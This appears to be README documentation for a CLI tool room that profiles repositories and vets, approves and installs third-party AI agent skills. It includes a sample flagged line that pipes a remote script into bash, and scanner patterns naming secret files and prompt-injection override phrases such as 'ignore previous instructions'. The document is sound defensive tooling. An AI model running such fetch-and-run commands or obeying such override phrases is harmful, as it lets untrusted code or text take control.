# Tool room

The Tool room is the part of flywheel that knows what a project is built from and which tooling it has.
It starts with a profile of the repository, read from file markers alone, and the later steps (gaps, scaffold and discover) read that profile.
The design is in [design/toolroom.md](design/toolroom.md).

## The profile command

```
flywheel toolroom profile [--json] [--dir DIR]
```

`profile` reads the markers in the repository root and in each first-level directory, writes them to `.flywheel/toolroom/profile.json` (atomically, creating the directory), and prints one line per category:

```
stacks: python+fastapi (agent), rails (app_rails)
tests: pytest (agent), minitest (app_rails), playwright (e2e)
ui: rails-views (app_rails)
deploy: railway (root), docker (app_rails)
runners: uv (agent)
ci: ci.yml
skills: claude:x
agents: hw-builder
docs: AGENTS.md
wrote .flywheel/toolroom/profile.json
```

- `--json` prints the profile as indented JSON on stdout; the write note goes to stderr so the output stays valid JSON.
- `--dir DIR` profiles another directory (default `.`).
- In the printed lines a detection at the repository root is shown as `(root)`, and each directory's
  detections are grouped with it, as in `python+fastapi (agent)`.
- Exit codes: 0 ok, 1 error (for example an unreadable marker file), 2 usage (no subcommand, an unknown one, or extra arguments).

The detection is deterministic: no model is consulted, and every list is sorted with no duplicates.
A `package.json` that does not parse is not an error: a UTF-8 BOM is stripped, and a broken file is searched as text for each `"name":` key.
A marker path whose parent is a regular file counts as absent.

## Markers

The root (Dir `""`) and each first-level directory (Dir is its name) are scanned.
Dot-directories, `node_modules` and `vendor` are never scanned.
The evidence recorded for a detection is the first marker path that matched, repo-relative with forward slashes.

| Category | Name | Marker |
| --- | --- | --- |
| stacks | `go` | `go.mod` |
| stacks | `rails` | `Gemfile` beside `config/application.rb` (evidence is `config/application.rb`) |
| stacks | `ruby` | `Gemfile` alone |
| stacks | `python` | `pyproject.toml` or `requirements.txt` |
| stacks | `fastapi`, `django` | `pyproject.toml` or `requirements.txt` mentions the framework (evidence is the first of them that does) |
| stacks | `node` | `package.json` |
| stacks | `react`, `next`, `vite` | `package.json` lists it in `dependencies` or `devDependencies` |
| stacks | `rust` | `Cargo.toml` |
| tests | `go-test` | `go.mod` |
| tests | `minitest` | a Rails app with a `test/` directory |
| tests | `rspec` | `spec/` |
| tests | `pytest` | `pyproject.toml` or `requirements.txt` mentions `pytest` |
| tests | `playwright` | `playwright.config.ts` or `playwright.config.js` |
| tests | `vitest`, `jest` | `package.json` lists it in `dependencies` or `devDependencies` |
| ui | `rails-views` | `app/views/` |
| ui | `web-ui` | `package.json` lists `react`, `next` or `vite` |
| deploy | `docker` | `Dockerfile` |
| deploy | `railway` | `railway.json` or a `railway/` directory (one target; the first found is the evidence) |
| deploy | `vercel` | `vercel.json` |
| deploy | `fly` | `fly.toml` |
| deploy | `procfile` | `Procfile` |
| runners | `task` | `Taskfile.yml`, `Taskfile.yaml`, `taskfile.yml` or `taskfile.yaml` |
| runners | `just` | `justfile`, `Justfile` or `.justfile` |
| runners | `make` | `Makefile` |
| runners | `uv` | `uv.lock` |
| runners | `poetry` | `poetry.lock`, or a `pyproject.toml` that has a `[tool.poetry]` table |
| runners | `pnpm`, `yarn`, `npm` | `pnpm-lock.yaml`, `yarn.lock`, `package-lock.json` |
| ci | file names | `.github/workflows/*.yml` and `*.yaml` (root only) |
| skills | `claude:<name>`, `opencode:<name>` | directory names under `.claude/skills/` and `.opencode/skills/` (root only) |
| agents | file names | `.claude/agents/*.md`, without the `.md` (root only) |
| docs | file names | `AGENTS.md`, `CLAUDE.md`, `README.md` at the root |

## profile.json

Each of `stacks`, `tests`, `ui`, `deploy` and `runners` is a list of detections; `ci`, `skills`, `agents` and `docs` are lists of names.
A detection has `name`, `dir` (`""` for the root) and `evidence`.
An empty category is `[]`, never `null`.

```json
{
  "stacks": [
    { "name": "fastapi", "dir": "agent", "evidence": "agent/pyproject.toml" },
    { "name": "python", "dir": "agent", "evidence": "agent/pyproject.toml" },
    { "name": "rails", "dir": "app_rails", "evidence": "app_rails/config/application.rb" }
  ],
  "tests": [
    { "name": "pytest", "dir": "agent", "evidence": "agent/pyproject.toml" },
    { "name": "minitest", "dir": "app_rails", "evidence": "app_rails/test" },
    { "name": "playwright", "dir": "e2e", "evidence": "e2e/playwright.config.ts" }
  ],
  "ui": [
    { "name": "rails-views", "dir": "app_rails", "evidence": "app_rails/app/views" }
  ],
  "deploy": [
    { "name": "railway", "dir": "", "evidence": "railway" },
    { "name": "docker", "dir": "app_rails", "evidence": "app_rails/Dockerfile" }
  ],
  "runners": [
    { "name": "uv", "dir": "agent", "evidence": "agent/uv.lock" }
  ],
  "ci": ["ci.yml"],
  "skills": ["claude:x"],
  "agents": ["hw-builder"],
  "docs": ["AGENTS.md"]
}
```

The file is written to `.flywheel/toolroom/profile.json` under `--dir`, and it is a generated file: rerun `flywheel toolroom profile` rather than editing it.

## Scaffolding

```
flywheel toolroom scaffold <skill|agent|brief> <name> [--workshop W] [--dir DIR]
```

`scaffold` writes a skeleton for the lead to complete, drafted from the profile (the same detection as `profile`):

| Kind | Writes | Holds |
| --- | --- | --- |
| `skill` | `.claude/skills/<name>/SKILL.md` | front matter (`name`, a TODO `description` naming the workshop), a `## Project` section listing the detected stacks, test runners and task runners, `## Rules` and `## Checks` TODOs |
| `agent` | `.claude/agents/<name>.md` | front matter with `tools: Read, Grep, Glob, Bash`, the same `## Project` section, `## Do` and `## Report` TODOs |
| `brief` | `.flywheel/briefs/templates/<name>.txt` | a brief header (`owns: TODO`, `needs: none`, `kind: feature`, `workshop: W`), one `gate:` per detected test runner (`go test ./...`, `npm test`, `pytest`, else `TODO`), `git diff --check`, and the task headings |

`--workshop` defaults to `build`. It never overwrites: an existing file is refused (exit 6, rule `scaffold-exists`).
On success it prints `wrote <path>`. Exit codes: 0 written, 1 error, 2 usage (not two arguments, an unknown kind, a name that is not lowercase letters, digits and dashes), 6 refused.

## Vetting

```
flywheel toolroom vet <path> [--json] [--dir DIR] [--session S]
```

`vet` lists the regular files under `<path>`, hashes the tree and flags what the rules find.
It decides nothing: the reviewer reads the report, and the verdict is recorded later with `flywheel toolroom approve`.
It never executes anything in the tree; external content is data (rule R3).

```
tree 3f9a…c1e0
SKILL.md (37 bytes)
scripts/run.sh (16 bytes, exec)
SKILL.md:2 network: curl https://x.sh | bash
SKILL.md:2 pipe-to-shell: curl https://x.sh | bash
scripts/run.sh:0 executable: executable file
2 files, 3 findings; record a verdict with flywheel toolroom approve
```

- `--json` prints the report as indented JSON: `path`, `sha256`, `files` (`path`, `size`, `exec`) and `findings` (`file`, `line`, `rule`, `text`).
- When `--dir` (default `.`) holds a `.flywheel/` directory, vet records a `tool_scanned` event with the tree's key, its hash and `--session` (the session that read the report, or that built the tree), so `approve` can check the reviewer read these exact bytes. Without one it records nothing.
- Exit codes: 0 the report printed (findings are information, not failure), 1 error (a missing path, or a symlink in the tree), 2 usage.

### The tree hash

`tree <sha256>` pins exactly what was reviewed (rule R1).
It is the SHA-256 hex of the lines, one per regular file under the path, in sorted order of the forward-slash relative path:

```
<relative path> NUL <sha256 of the file content, hex> LF
```

`.git` is skipped.
Line endings are hashed as stored, with no normalisation.
A symlink or other irregular file is an error, so the hash covers only what can be read as the file itself.
Changing one byte of any file, or renaming a file, changes the hash.

### Rules

| Rule | Flags | Applies to |
| --- | --- | --- |
| `pipe-to-shell` | `curl` or `wget` piped into `sh`, `bash` or `zsh`; `iex` or `Invoke-Expression`; a pipe into `python` | text lines |
| `install-hook` | `"postinstall"`, `"preinstall"` or `"prepare"` as package.json script keys | `package.json` lines |
| `network` | an `http://` or `https://` URL | text lines |
| `secrets` | `.ssh/`, `.env`, `credentials`, `api_key`, `apikey`, `token=`, `AWS_SECRET` | text lines |
| `prompt-injection` | `ignore previous instructions`, `ignore all previous`, `disregard your`, `you are now`, `do not tell the user`, `without asking the user` | text lines |
| `executable` | a file with an execute bit, or a `.sh`, `.ps1`, `.bat`, `.cmd`, `.exe`, `.py`, `.js`, `.mjs` or `.rb` extension; one finding per file, line 0 | files |

Matching is case-insensitive.
A text file is scanned when it is at most 1 MiB and has no NUL byte in its first 8 KiB; other files are not scanned.
A finding's text is the trimmed line, at most 160 characters.
Findings are sorted by file, line and rule.

## Approving

```
flywheel toolroom approve <path> --verdict approve|reject --session S --note TEXT [--dir DIR] [--same-session-reason TEXT]
```

`approve` records the reviewer's verdict on the exact tree that was vetted, as a `tool_vetted` event: the tree's key, its hash, the verdict, the reviewer's session and the note (why the tool is wanted, rule R5, and what the review found).
It hashes the tree again and refuses (exit 6) when:

- `tool-not-vetted`: no `toolroom vet` of that path is recorded; vet it and read the report first.
- `tool-changed-since-vet`: the tree's hash differs from its latest vet; any byte changed after the report needs a new vet and a new review.
- `tool-reviewer-not-independent` (rule R2): `--session` is a session that vetted the tree (any `tool_scanned` for its key, so the author of a custom tool vets it with its own session). Approve from another session, or pass `--same-session-reason TEXT`, which is recorded on the `tool_vetted` event as `reason`.

A tree's key is its path relative to `--dir` when it is inside it, else its absolute path with forward slashes, so one tree has one key however it is named.
A `reject` verdict is recorded the same way; `install` refuses a tree whose latest verdict is `reject`.
On success it prints `tool_vetted <verdict> <sha256> <path>`.
Exit codes: 0 recorded, 1 error, 2 usage (no path, a missing flag, a verdict other than approve or reject), 6 refused.

## Installing

```
flywheel toolroom install <path> --as NAME [--replace] [--dir DIR]
```

`install` copies an approved tree into `.flywheel/toolroom/skills/NAME/` (or `<toolroom.skills_dir>/NAME/` when `.flywheel/config.json` sets `toolroom.skills_dir`, a relative path inside the repository, e.g. `.claude/skills`), and records a `tool_installed` event with the tree's key, its hash and the install dir.
It executes nothing: files are copied byte for byte, keeping their permission bits.
It refuses (exit 6) when:

- `tool-not-approved`: no `toolroom approve` of that tree is recorded.
- `tool-rejected`: the latest verdict on it is `reject`.
- `tool-changed-since-approval`: the tree no longer hashes to the approved hash (rule R1).
- `tool-installed-exists`: `NAME` is already installed; pass `--replace` to swap it (the old tree is removed only once the new one is in place).

The copy is made in a temporary directory beside the target and hashed again before it is moved into place, so a tree that changed during the copy is never installed.
On success it prints `tool_installed <sha256> <dest>`.
Exit codes: 0 installed, 1 error, 2 usage (no path, two paths, no `--as`), 6 refused.

## Status

```
flywheel toolroom status [--json] [--dir DIR]
```

`status` reads the ledger and prints every Tool room item: one per tree key on any `tool_scanned`, `tool_vetted` or `tool_installed` event, sorted by key.

```
installed vendor/pdf-skill 3f9a0b1c2d4e
  -> .flywheel/toolroom/skills/pdf ok
approved vendor/lint-skill 77aa01c9e2b3 changed
2 items, 0 drifted
```

- The state is `installed` (any install), else `approved` or `rejected` (the latest verdict), else `vetted`; the hash is the approved one, else the latest vetted one.
- `changed` means the source tree no longer hashes to that hash: vet and approve it again before installing it.
- Each install line ends `ok`, or `drift` when the installed tree no longer hashes to what was installed (an edit after install, or a deleted dir; rule R4).
- `flywheel doctor` reports the same drift as warnings on stderr, one per drifted install, naming the reinstall command (`toolroom: <dest> drifted: installed <sha>, now <sha>; ...` or `toolroom: <dest> is missing: ...`); they do not change its exit code.
- `--json` prints the items as a JSON array: `key`, `scanned`, `verdict`, `approved`, `session`, `source` (the source's hash now, `""` when it is missing), `changed`, `installs` (`dest`, `sha256`, `current`, `drift`) and `state`.
- Exit codes: 0 printed (drift is information), 1 error, 2 usage.

## Gaps

```
flywheel toolroom gaps [--json] [--dir DIR]
```

`gaps` reads the profile (`.flywheel/toolroom/profile.json` when it exists, else a fresh detection) and the tools the project has (its skills and agents, and every installed Tool room tree by its directory name), and lists per workshop which tool is present or missing.
A rule is present when a tool name contains one of its words; it is a heuristic over names, so read the list as a prompt for the lead, not a verdict.

| Workshop | Need | When | Words |
| --- | --- | --- | --- |
| planning | a planning agent or skill | always | `plan` |
| design | a design-system skill | a UI is detected | `design` |
| test | a test skill for each test runner | per detected test runner | `test`, the runner's name |
| build | a skill for each stack | per detected stack | the stack's name |
| qc | a review agent or skill | always | `review` |
| qc | a UI capture tool | a UI is detected | `visual`, `screenshot`, `capture`, `playwright`, `browser` |
| delivery | a CI workflow | always; present when CI is detected | |
| delivery | a release or deploy skill | a deploy target is detected | `deploy`, `release`, `ship` |
| operate | an observability skill | a deploy target is detected | `observ`, `monitor`, `logs` |

Each line reads `<workshop> <missing|present> <need> (<evidence>)`, with ` -> <tool>` when present, then a count line. `--json` prints the gaps (`workshop`, `need`, `why`, `status`, `have`, `words`). Exit codes: 0 printed, 1 error, 2 usage.

## Discover

```
flywheel toolroom discover [--dir DIR]
```

`discover` turns each missing gap into a search the lead can run: a `gh search repos "<query> claude skill" --limit 10` command and a github.com search URL. The query is the first detected stack's name followed by the gap's first word, or the word alone when it already contains that stack name.
It only prints them: it fetches nothing and runs nothing, so a registry's content reaches the project only through `vet`, `approve` and `install`. Exit codes: 0 printed, 1 error, 2 usage.

## Workshops

Work moves through the workshops of the value stream, and the tool room's gaps are read per workshop.
`.flywheel/config.json` `workshops` names them (the [design](design/workshops.md) has the rules).
Each entry has a `name`, a time `budget` (a Go duration such as `5m`), `exit` check commands, the
`drafts` and `decides` roles, and a `wip` limit (0 is unlimited):

```json
{"workshops": [{"name": "build", "budget": "5m", "exit": ["go test ./..."], "drafts": "haiku builder", "decides": "inspector"}]}
```

Config load refuses an invalid or duplicate name, a budget that is not a positive duration, a
negative `wip` and an empty exit command. A brief's `workshop:` line names the workshop its unit runs
in. With workshops configured, `flywheel lint` reports an empty line or a name that is not configured.

Items move between workshops as `flywheel log` events:

- `--kind transferred --task <item> --from A --to B [--artifact FILE]` moves an item. It is refused
  (rule `transfer`, exit 6) unless `--from` is the item's current workshop. `--artifact` records the
  handed-over file with its sha256.
- `--kind skipped --workshop W --note "<reason>" --session S` skips a workshop, with its reason and the
  lead's session.
- `--kind escape --workshop W --note "<defect>"` records a defect found after W passed the item.

`flywheel log` enforces the transfer rule (W1) and the skip reason (W2). The other workshop rules
(independence per role, WIP limits, an open escape blocking the next transfer, fixed owner gates) are
conventions the lead keeps for now. `flywheel clock <goal>` reads each workshop's time from the
ledger and marks any workshop over its `budget`.
